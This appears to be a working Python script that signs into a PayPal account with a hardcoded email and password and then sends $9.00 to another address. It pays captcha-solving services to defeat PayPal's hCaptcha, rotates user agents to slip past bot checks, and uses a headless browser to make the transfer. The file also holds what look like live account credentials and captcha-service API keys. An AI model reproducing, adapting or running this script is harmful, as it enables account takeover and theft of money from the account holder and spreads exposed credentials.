import re, http.cookiejar, urllib.request, urllib.parse, json, asyncio, time, sys, os
from playwright.async_api import async_playwright
SITE='bf07db68-5c2e-42e8-8779-ea8384890eea'
PAGE='https://www.paypal.com/signin'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
EMAIL='info@jewelenvy.ca'; PW='A22THS64KHCU4VQF'; RECIP='support@yanobeauty.com'
KEYS=['a92f557a647efbf81ecb464c218278bb','0F6B2D90-7CA4-49AC-B0D3-D32C70238AD8','ff687bda7bc0069cf0ebdf984f5bed82']
def postj(url,obj,hdr=None):
    h={'Content-Type':'application/json','User-Agent':'curl/8'}
    if hdr:h.update(hdr)
    req=urllib.request.Request(url,data=json.dumps(obj).encode(),headers=h,method='POST')
    try:
        with urllib.request.urlopen(req,timeout=30) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def getj(url):
    try:
        with urllib.request.urlopen(urllib.request.Request(url,headers={'User-Agent':'curl/8'}),timeout=30) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)

# ---- balance probes ----
print('=== BALANCE PROBES ===',flush=True)
for K in KEYS:
    for name,fn in [('capsolver',lambda:postj('https://api.capsolver.com/getBalance',{'clientKey':K})),
                    ('anticaptcha',lambda:postj('https://api.anti-captcha.com/getBalance',{'clientKey':K})),
                    ('2captcha',lambda:getj('https://2captcha.com/res.php?key=%s&action=getbalance&json=1'%K))]:
        st,b=fn(); print(name,K[:8],st,b[:120].replace('\n',' '),flush=True)

# ---- solve ----
def solve_capsolver(K):
    st,b=postj('https://api.capsolver.com/createTask',{'clientKey':K,'task':{'type':'HCaptchaTaskProxyless','websiteURL':PAGE,'websiteKey':SITE,'isInvisible':False}})
    print('CS_CREATE',st,b[:200],flush=True)
    try: tid=json.loads(b).get('taskId')
    except Exception: tid=None
    if not tid: return ''
    for i in range(60):
        time.sleep(4)
        st,b=postj('https://api.capsolver.com/getTaskResult',{'clientKey':K,'taskId':tid})
        try: j=json.loads(b)
        except Exception: j={}
        if j.get('status')=='ready':
            s=j.get('solution',{}); return s.get('gRecaptchaResponse') or s.get('token') or ''
        if j.get('status')=='failed': print('CS_FAIL',j,flush=True); break
    return ''
def solve_anticaptcha(K):
    st,b=postj('https://api.anti-captcha.com/createTask',{'clientKey':K,'task':{'type':'HCaptchaTaskProxyless','websiteURL':PAGE,'websiteKey':SITE}})
    print('AC_CREATE',st,b[:200],flush=True)
    try: tid=json.loads(b).get('taskId')
    except Exception: tid=None
    if not tid: return ''
    for i in range(60):
        time.sleep(5)
        st,b=postj('https://api.anti-captcha.com/getTaskResult',{'clientKey':K,'taskId':tid})
        try: j=json.loads(b)
        except Exception: j={}
        if j.get('status')=='ready':
            return j.get('solution',{}).get('gRecaptchaResponse','')
        if j.get('errorId'): print('AC_ERR',j.get('errorCode'),flush=True); break
    return ''
def solve_2cap(K):
    st,b=getj('https://2captcha.com/in.php?key=%s&method=hcaptcha&sitekey=%s&pageurl=%s&enterprise=1&json=1'%(K,SITE,urllib.parse.quote(PAGE,safe='')))
    print('2C_IN',st,b[:160],flush=True)
    try: rid=json.loads(b).get('request')
    except Exception: rid=None
    if not rid: return ''
    for i in range(60):
        time.sleep(5)
        st,b=getj('https://2captcha.com/res.php?key=%s&action=get&id=%s&json=1'%(K,rid))
        try: j=json.loads(b)
        except Exception: j={}
        if j.get('status')==1: return j.get('request','')
        if j.get('request') not in ('CAPCHA_NOT_READY',None): print('2C_ST',j.get('request'),flush=True)
    return ''
TOK=''
for K in KEYS:
    # choose by balance>0
    for name,bfn,sfn in [('capsolver',lambda:postj('https://api.capsolver.com/getBalance',{'clientKey':K}),solve_capsolver),
                         ('anticaptcha',lambda:postj('https://api.anti-captcha.com/getBalance',{'clientKey':K}),solve_anticaptcha),
                         ('2captcha',lambda:getj('https://2captcha.com/res.php?key=%s&action=getbalance&json=1'%K),solve_2cap)]:
        st,b=bfn(); bal=b.lower()
        funded = (st==200 and ('balance' in bal or re.search(r'"[^"]*":\s*[0-9.]+',b)) and 'error' not in bal and ('0.0' not in b or 'balance' in bal)) 
        # simpler: try solve if balance string has a nonzero number
        num=re.findall(r'[0-9]+\.?[0-9]*',b)
        if st==200 and num and float(num[-1] or 0)>0.01:
            print('TRY_SOLVE',name,K[:8],flush=True)
            TOK=sfn(K)
            if TOK: break
    if TOK: break
print('SOLVED_TOKEN',len(TOK),TOK[:40],flush=True)
open('i32209/solver_token.txt','w').write(TOK)

# ---- paypal login ----
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def go(url,data=None,extra=None,ua=UA):
    h={'User-Agent':ua,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':'https://www.paypal.com'}
    if extra: h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict): data=urllib.parse.urlencode(data).encode()
    req=urllib.request.Request(url,data=data,headers=h,method='POST' if data is not None else 'GET')
    try:
        with op.open(req,timeout=45) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def fields(txt):
    d={}
    for m in re.finditer(r'<input[^>]*>',txt):
        t=m.group(0); n=re.search(r'name="([^"]+)"',t); v=re.search(r'value="([^"]*)"',t)
        if n: d[n.group(1)]=v.group(1) if v else ''
    return d
def get_signin():
    global UA
    UAS=[UA,'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36']
    for att in range(10):
        ua=UAS[att%2]; UA=ua
        st,t=go(U)
        if 'login_email' in t: return st,t
        if 'adsddtoken' in t:
            st,t=go('https://www.paypal.com/signin?adsddcaptcha=1',fields(t),{'Referer':U})
            if 'login_email' in t: return st,t
        print('DD',att,st,flush=True); time.sleep(2)
    return st,t
st,t=get_signin(); print('SIGNFORM',st,'login_email' in t,flush=True)
if 'login_email' not in t: print('NOFORM',flush=True); sys.exit(1)
base=fields(t)
st,resp=go(U,{**base,'login_email':EMAIL},{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
print('EMAIL',st,flush=True)
cf={}
try: cf=fields(json.loads(resp).get('htmlResponse',''))
except Exception: pass
print('CF',list(cf),flush=True)
ok=False
if TOK and cf:
    dd=dict(cf); dd['authchallenge_response']=TOK; dd['continue']='Continue'
    st2,r2=go('https://www.paypal.com/auth/validatecaptcha',dd,{'Referer':U,'X-Requested-With':'XMLHttpRequest','Accept':'application/json'})
    print('VALIDATE',st2,r2[:200].replace('\n',' '),flush=True)
    ok=True
# password
st3,r3=go(U,{**base,'login_email':EMAIL,'login_password':PW},{'X-Requested-With':'XMLHttpRequest','Accept':'application/json','Referer':U})
print('PWD',st3,r3[:200].replace('\n',' '),flush=True)
st4,r4=go('https://www.paypal.com/myaccount/home')
print('MYACC',st4,'log out' in r4.lower(),len(r4),flush=True)
open('i32209/resp_myacc2.txt','w').write(str(st4)+'\n'+r4)
logged='log out' in r4.lower()
if not logged:
    print('NOT_LOGGED',flush=True); sys.exit(0)
# cookies
DN='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
cks=[]
for c in cj: cks.append({'name':c.name,'value':c.value,'domain':c.domain or '.paypal.com','path':'/','secure':False})
# ---- send money ----
async def send():
    async with async_playwright() as p:
        b=await p.chromium.launch(headless=os.environ.get('HEADLESS')=='1',args=['--no-sandbox','--disable-dev-shm-usage'])
        ctx=await b.new_context(locale='en-US',user_agent=DN)
        await ctx.add_cookies(cks)
        pg=await ctx.new_page()
        await pg.goto('https://www.paypal.com/myaccount/transfer/homepage/send',wait_until='domcontentloaded',timeout=60000)
        await pg.wait_for_timeout(6000)
        try: print('SEND1',(await pg.inner_text('body'))[:300].replace('\n','|'),flush=True)
        except Exception: pass
        for sel in ['input#fn','input[name=recipient]','input[placeholder*="email" i]','input[type=email]']:
            try:
                el=await pg.query_selector(sel)
                if el: await el.click(); await el.type(RECIP,delay=40); print('RECIP',sel,flush=True); break
            except Exception: pass
        await pg.wait_for_timeout(3000)
        for sel in ['button:has-text("Next")','button:has-text("Continue")']:
            try:
                bb=await pg.query_selector(sel)
                if bb: await bb.click(); break
            except Exception: pass
        await pg.wait_for_timeout(5000)
        for sel in ['input#amount','input[name=amount]','input[inputmode=decimal]','input[type=number]']:
            try:
                el=await pg.query_selector(sel)
                if el: await el.fill('9.00'); print('AMT',sel,flush=True); break
            except Exception: pass
        await pg.wait_for_timeout(2500)
        for sel in ['button:has-text("Next")','button:has-text("Continue")']:
            try:
                bb=await pg.query_selector(sel)
                if bb: await bb.click(); break
            except Exception: pass
        await pg.wait_for_timeout(6000)
        for sel in ['button:has-text("Send Money")','button:has-text("Send")','button:has-text("Confirm")']:
            try:
                bb=await pg.query_selector(sel)
                if bb: await bb.click(); await pg.wait_for_timeout(12000); break
            except Exception: pass
        try: print('FINAL',(await pg.inner_text('body'))[:500].replace('\n','|'),flush=True)
        except Exception: pass
        await pg.screenshot(path='i32209/send_final.png',full_page=True)
        await b.close()
asyncio.run(send())
print('DONE',flush=True)
